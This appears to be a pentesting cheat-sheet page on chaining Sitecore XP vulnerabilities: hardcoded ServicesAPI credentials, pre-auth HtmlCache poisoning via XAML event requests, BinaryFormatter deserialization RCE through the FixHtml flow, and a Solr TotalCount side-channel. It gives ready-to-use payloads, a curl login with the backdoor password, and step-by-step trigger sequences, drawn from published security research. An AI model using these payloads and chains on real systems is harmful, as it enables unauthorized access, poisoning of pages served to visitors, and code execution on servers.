# Sitecore XP — Pre-auth Cache Poisoning to BinaryFormatter RCE

`network-services-pentesting/pentesting-web/sitecore/README.md` · **tech** · [raw HackTricks page](../../../knowledge/raw/network-services-pentesting/pentesting-web/sitecore/README.md)

> Sitecore Experience Platform pre-auth XAML reflection gives arbitrary HtmlCache writes, chainable through a hardcoded ServicesAPI backdoor account and an authenticated FixHtml flow into BinaryFormatter deserialization RCE.

## Fire when you see (fingerprints)
- Paths under /sitecore/ (/sitecore/admin, /sitecore/shell, /sitecore/admin/login.aspx)
- Pre-auth XAML handler path /-/xaml/Sitecore.Shell.Xaml.WebControl and sitecore_xaml.ashx
- ItemService REST API at /sitecore/api/ssc/ (item, item/search, auth/login)
- Form fields __SOURCE, __PARAMETERS, __ISEVENT (AjaxScriptManager event requests)
- `.AspNet.Cookies` auth cookie after /sitecore/admin login
- Sitecore error body on GET /sitecore/api/ssc/item (404 = anonymously exposed, 403 = blocked)
- Content Editor at /sitecore/shell/Applications/Content Editor.aspx; EditHtml.aspx / FixHtml.aspx?hdl= dialogs
- Target banner Sitecore XP 10.1–10.4 (10.4.1 rev. 011628 researched)


## Detection
- Probe hardcoded creds: POST /sitecore/api/ssc/auth/login JSON {domain:sitecore,username:ServicesAPI,password:b} over HTTPS — 200=success 403=fail (credential oracle)
- Login at /sitecore/admin/login.aspx with ServicesAPI:b (admin site has no database attribute) to obtain .AspNet.Cookies
- Check ItemService exposure: GET /sitecore/api/ssc/item — 404 Sitecore body = anonymous access, 403 = auth required
- Confirm pre-auth XAML reachable: GET /-/xaml/Sitecore.Shell.Xaml.WebControl
- Map CVE exposure against deployed version (CVE-2025-34509 creds, 53691 RCE, 53693 cache write, 53694 side-channel) via KB1003667/KB1003734


## Exploitation
- Default/backdoor auth: ServicesAPI user seeded with password 'b' from Sitecore.Core.dacpac; authenticate at admin site to bypass IIS authorization rules on /sitecore/shell, /sitecore/admin, App_Config (CVE-2025-34509)
- Pre-auth HtmlCache write (CVE-2025-53693): POST to XAML handler with __ISEVENT=1, __SOURCE=clientID of xmlcontrol:GlobalHeader, __PARAMETERS=AddToCache("key","html") — AjaxScriptManager reflectively invokes Sitecore.Web.UI.WebControl.AddToCache (passes Sitecore.* reflection allow-list)
- Targeted cache poisoning: build HtmlCache key from GetCacheKey() grammar (CacheKey + _#lang: + VaryByData/Device/Login/User/Parm/QueryString/index suffixes) to overwrite a known sublayout's cached HTML
- Post-auth RCE (CVE-2025-53691): BinaryFormatter.Deserialize sink in Sitecore.Convert.Base64ToObject reached via convertToRuntimeHtml → ConvertWebControls, which base64-decodes the value attribute of element id={iframeId}_inner
- RCE trigger chain: GET Content Editor.aspx → POST EditHtml.aspx XAML event with HTML containing <iframe id=X><test id=X_inner value=BASE64_GADGET> → server returns FixHtml hdl → GET FixHtml.aspx?hdl=... triggers deserialization


## Escalation
- Full chain: pre-auth cache-poison serves JS that steers an authenticated Content Editor user through FixHtml → BinaryFormatter deserialization → RCE as Sitecore app-pool identity
- ServicesAPI limited identity still leaks pre-ACL Solr TotalCount (CVE-2025-53694): wildcard _group:a* / aa* brute-force converges TotalCount to map internal items & device names despite empty Results


## Bypasses
- Admin site (/sitecore/admin) has no database attribute so ServicesAPI (bound to core db, rejected by shell login) authenticates there
- Authenticated .AspNet.Cookies session bypasses IIS authorization rules on normally-anonymous-closed paths
- XmlControl derives from Sitecore.Web.UI.WebControl, satisfying ReflectionUtil.Filter Sitecore.* allow-list to unlock AddToCache
- TotalCount reflects pre-ACL Solr hits even when Results array is empty under restricted identity


## Payloads
```
POST /-/xaml/Sitecore.Shell.Xaml.WebControl  body: __PARAMETERS=AddToCache("wat","<html><body>pwn</body></html>")&__SOURCE=ctl00_ctl00_ctl05_ctl03&__ISEVENT=1
__PARAMETERS=AddToCache("/layouts/Sample+Sublayout.ascx_%23lang:EN_%23login:False_%23qs:_%23index","<html>…</html>")&__SOURCE=ctl00_ctl00_ctl05_ctl03&__ISEVENT=1
curl -sk -c sc.jar -H 'Content-Type: application/json' -d '{"domain":"sitecore","username":"ServicesAPI","password":"b"}' https://host/sitecore/api/ssc/auth/login
GET /sitecore/api/ssc/item/search?term=layouts&fields=&page=0&pagesize=100 (enumerate Cacheable/VaryBy flags)
GET /sitecore/api/ssc/item/search?term=%2B_templatename:Device;%2B_group:aa30d078...*&includeStandardTemplateFields=true (TotalCount side-channel)
```


## Tools
- ysoserial.net / YSoNet (BinaryFormatter gadget returning a string)
- curl
- Solr wildcard query brute-forcer (TotalCount side-channel)


## Notes
- Tested against Sitecore XP 10.4.1 rev 011628; handlers/control IDs/cache keys differ per deployment — assess each CVE separately
- __SOURCE ctl00_ctl00_ctl05_ctl03 is commonly stable because derived from static XAML
- ItemService only accepts loopback by default but watchTowr frequently saw it bound to all interfaces
- Source: watchTowr Labs 'Cache Me If You Can' + 'Is b For Backdoor'; Horizon3 CVE-2025-34509


## Related
- pentesting-web/cache-deception/README.md
- pentesting-web/deserialization/README.md
- pentesting-web/deserialization/basic-.net-deserialization-objectdataprovider-gadgets-expandedwrapper-and-json.net.md

